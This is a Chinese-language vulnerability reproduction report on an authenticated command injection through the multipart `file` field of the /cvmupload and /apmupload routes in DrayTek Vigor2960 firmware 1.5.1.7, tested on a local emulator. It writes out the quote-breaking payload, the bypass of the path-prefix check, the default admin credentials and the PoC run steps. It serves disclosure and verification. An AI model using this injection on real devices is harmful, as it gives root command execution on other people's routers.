# VULN-upload-file-param-cmdinj —— DrayTek Vigor2960 1.5.1.7 认证后 `/cvmupload`、`/apmupload` multipart 普通字段 `file` 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 PATH_INFO 上传路由 `/cvmupload`（file offset 0x9ff8）与 `/apmupload`（file offset 0xcf34）。两者读 multipart 普通字段 `dir`、`file`，拼出 `/data/<dir>/<file>/<filename>` 后执行 `system("mv '<tmp>' '<path>'")`（`snprintf(cmd, 0x80, "mv '%s' '%s'", ...)`）。1.5.1.7 新增的字符白名单（file offset 0xec50，黑名单表 0xafa4）只作用于 multipart 文件名；普通字段 `file` 既不校验也不转义（`libcgi.so.1` 的 `cgiEscape` 只替换 `<`、`>`、`&`），单个单引号即可闭合 shell 参数
- 触发：管理员会话下 multipart POST `/cgi-bin/mainfunction.cgi/cvmupload`（`dir=cvm`）与 `/cgi-bin/mainfunction.cgi/apmupload`（`action=apm_map_upload`、`dir=apm`），普通字段 `file` 值形如 `files';echo <本次运行的 nonce> > /www/<标记文件>;#`
- 可观察现象（对照 → 触发）：
  - 对照：`file=files` 正常上传（cvmupload HTTP 200 正文 `1\n`；apmupload HTTP 200 并回显 `command = mv '/tmp/...' '/data/apm/files/seed.json'`），`GET /<标记文件>` 保持 HTTP 404
  - 触发：注入的命令在 lighttpd 的 CGI 子进程里以 root 执行，`GET /<标记文件>` 返回 HTTP 200，正文恰为本次运行的 nonce（`Content-Length: 28` = 27 字节 nonce + 换行）；apmupload 的响应正文直接把未转义的 `file` 值拼进 `command = mv ...` 回显出来
- 证据（本目录）：
  - `evidence/VULN-upload-file-param-cmdinj.pcap` —— 148 帧真实 dumpcap 抓包（sha256 `a1f3ef810a068a2bbe724c22726bd18f1f6189c1ed296ee59f6766ad44f57ef8`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-upload-file-param-cmdinj.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要管理员认证（固件出厂默认口令 `admin/admin`，仅在本地仿真环境使用；真实设备请用各自口令）
- 注入点是与文件部件同名的普通 multipart 字段 `file`（`Content-Disposition: form-data; name="file"`，无 `filename=`）；文件部件的 `filename=` 走 1.5.1.7 白名单，不能用来注入
- 目标路径前缀检查（`strncmp(path, "/data/cvm/files", ...)` / `"/data/apm/files"`）被 `file=files';...;#` 绕过：拼出的 `/data/cvm/files';...` 仍以 `/data/cvm/files` 开头
- 明确规定不覆盖：其他 PATH_INFO 上传路由（hunt 阶段已确认它们对 filename 有白名单，例如 `/uploadlangs`、`/swmconfigupload`、`/commonupload`）；真机

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内用 `qemu-arm-static` + `chroot /fw` 跑原厂用户态程序（vendor lighttpd，mod_cgi 调 `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`，验证完 `docker rm -f vigor2960-1517`
- 容器内只有 lighttpd 在跑；APM/CVM 等守护进程未起（相关 action 会返回 -5），与上传命令注入无关
- 与真实设备的差异：qemu-user 仿真（无内核模块、无 `/proc`），仅验证了 HTTP 上传路径与命令执行结果

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/preflight.sh" --profile repro
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-upload-file-param-cmdinj.py" \
     --target http://127.0.0.1:18096 --cve VULN-upload-file-param-cmdinj \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-upload-file-param-cmdinj.py --target http://127.0.0.1:18096`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头，并写进注入命令的标记文件内容里）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-upload-file-param-cmdinj.pcap`，148 帧，26876 字节，sha256 `a1f3ef810a068a2bbe724c22726bd18f1f6189c1ed296ee59f6766ad44f57ef8`
- 本次运行 nonce：`RV-3ba9f269d179c6029e09e1ea`（见 `MANIFEST.json`；PCAP 原始字节里可检索到它，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18096`，started_at=`2026-12-21T05:11:21Z`，stopped_at=`2026-12-21T05:11:25Z`，tag=`rv-VULN-upload-file-param-cmdinj-1797829881-1211126`
- 复核：`capinfos evidence/VULN-upload-file-param-cmdinj.pcap`；`grep -a 'RV-3ba9f269d179c6029e09e1ea' evidence/VULN-upload-file-param-cmdinj.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，共 12 个 HTTP 请求 / 12 个响应）：

| 帧 | 请求 | 响应 |
|---|---|---|
| 6 | POST `/cgi-bin/mainfunction.cgi`（`get_validation_code`） | 10: 200 |
| 18 | POST `/cgi-bin/mainfunction.cgi`（`action=login`，admin/admin） | 24: 200（`Set-Cookie: SESSION_ID_VIGOR`） |
| 32 | GET `/rv_RV3ba9f269d1_c.txt`（注入前） | 34: 404（345 B 错误页） |
| 44 | POST `/cgi-bin/mainfunction.cgi/cvmupload`（对照 `file=files`） | 48: 200 |
| 56 | GET `/rv_RV3ba9f269d1_c.txt`（对照后） | 58: 404 |
| 68 | POST `/cgi-bin/mainfunction.cgi/cvmupload`（触发） | 72: 200 |
| 80 | GET `/rv_RV3ba9f269d1_c.txt`（回读） | 82: 200，28 B = nonce + `\n` |
| 90 | GET `/rv_RV3ba9f269d1_a.txt`（注入前） | 92: 404 |
| 102 | POST `/cgi-bin/mainfunction.cgi/apmupload`（对照 `file=files`） | 108: 200 |
| 114 | GET `/rv_RV3ba9f269d1_a.txt`（对照后） | 118: 404 |
| 128 | POST `/cgi-bin/mainfunction.cgi/apmupload`（触发） | 134: 200 |
| 140 | GET `/rv_RV3ba9f269d1_a.txt`（回读） | 144: 200，28 B = nonce + `\n` |

### 5.2 关键响应 / 日志

- 对照（cvmupload，`file=files`）：HTTP 200，正文 `1\n`；`GET /rv_RV3ba9f269d1_c.txt` → HTTP 404
- 触发（cvmupload，`file="files';echo RV-3ba9f269d179c6029e09e1ea > /www/rv_RV3ba9f269d1_c.txt;#"`）：上传 HTTP 200 正文 `1\n`；随后 `GET /rv_RV3ba9f269d1_c.txt` → HTTP 200，正文 `RV-3ba9f269d179c6029e09e1ea\n`
- 对照（apmupload，`file=files`）：HTTP 200，正文开头 `1\n[cvmupload]: apm, files\n[doAPMUpload]: ...\n[doAPMUpload]: command = mv '/tmp/cgilib...' '/data/apm/files/seed.json'`；`GET /rv_RV3ba9f269d1_a.txt` → HTTP 404
- 触发（apmupload，`file="files';echo RV-3ba9f269d179c6029e09e1ea > /www/rv_RV3ba9f269d1_a.txt;#"`）：HTTP 200，正文回显 `[doAPMUpload]: path = /data/apm/files';echo RV-3ba9f269d179c6029e09e1ea > /www/rv_RV3ba9f269d1_a.txt;#/seed.json` 与 `[doAPMUpload]: command = mv '/tmp/cgilib...' '/data/apm/files';echo RV-3ba9f269d179c6029e09e1ea > /www/rv_RV3ba9f269d1_a.txt;#/seed.json'`；随后 `GET /rv_RV3ba9f269d1_a.txt` → HTTP 200，正文 `RV-3ba9f269d179c6029e09e1ea\n`
- 回读正文里的 nonce 是本次运行才由 `repro-verify.sh` 生成、经 `REPRO_NONCE` 传入 PoC 的随机值：只有注入命令真的在 CGI 进程里执行（以 root 写 `/www`），该文件才可能存在并返回它

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | HTTP 200 body `admin`，带 `SESSION_ID_VIGOR`（见 PoC `auth:` 行） |
| 对照（cvmupload） | `dir=cvm`、`file=files`、文件部件 `filename=seed.bin` | HTTP 200 正常上传，不产生标记文件 | HTTP 200 body `1\n`；标记文件 404 |
| 触发（cvmupload） | `file="files';echo <nonce> > /www/rv_RV3ba9f269d1_c.txt;#"` | 命令执行，回读等于 nonce | 上传 200；GET 200 body `RV-3ba9f269d179c6029e09e1ea\n` |
| 对照（apmupload） | `action=apm_map_upload`、`dir=apm`、`file=files`、`filename=v1517apm.txt` | HTTP 200 正常上传并回显 `command = mv`，不产生标记文件 | HTTP 200；标记文件 404 |
| 触发（apmupload） | `file="files';echo <nonce> > /www/rv_RV3ba9f269d1_a.txt;#"` | 命令执行，回读等于 nonce | 上传 200 且回显拼接后的 `command`；GET 200 body `RV-3ba9f269d179c6029e09e1ea\n` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 的固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证 WAN 侧暴露、其他固件版本
- 只测了 `/cvmupload` 与 `/apmupload` 两条路由；注入只用 `echo` 写 `/www` 标记文件并回读（未做持久化、提权、配置修改等后续利用）
- 1.5.1.7 的初始化脚本会把 `/www` 目录保留在镜像内（可写）；真实设备上 `/www` 是否可写未验证
- 与 1.5.1.6 的 CVE-2026-155181 / CVE-2026-155182（同两条路由的 multipart **filename** 命令注入）属同一路由的修复不完整：1.5.1.7 只对 `filename` 加了白名单，普通字段 `file` 仍然直达 shell
- `evidence/VULN-upload-file-param-cmdinj.pcap` 里可见实验环境默认口令 `admin/admin` 的 base64 与 `SESSION_ID_VIGOR` 会话值（出厂默认、仅本地仿真，非真实设备凭据）
- hunt 阶段的证据（sealed JSON、无 PCAP）在归档目录 `../draytek_vigor2960_1.5.1.7_build/hunt/findings/VULN-upload-file-param-cmdinj.md`，与本复现交付互相独立

## 8. 参考

- NVD：CVE-2026-155181（1.5.1.6 apmupload filename 命令注入）、CVE-2026-155182（1.5.1.6 cvmupload filename 命令注入）
- 本固件静态分析：`mainfunction.cgi` file offset 0x9ff8（`/cvmupload`）、0xcf34（`/apmupload`）、0xec50/0xafa4（名称白名单）、`libcgi.so.1` 0x3ad0（`cgiEscape`）；反汇编存档 `../draytek_vigor2960_1.5.1.7_build/work/dis17.txt`
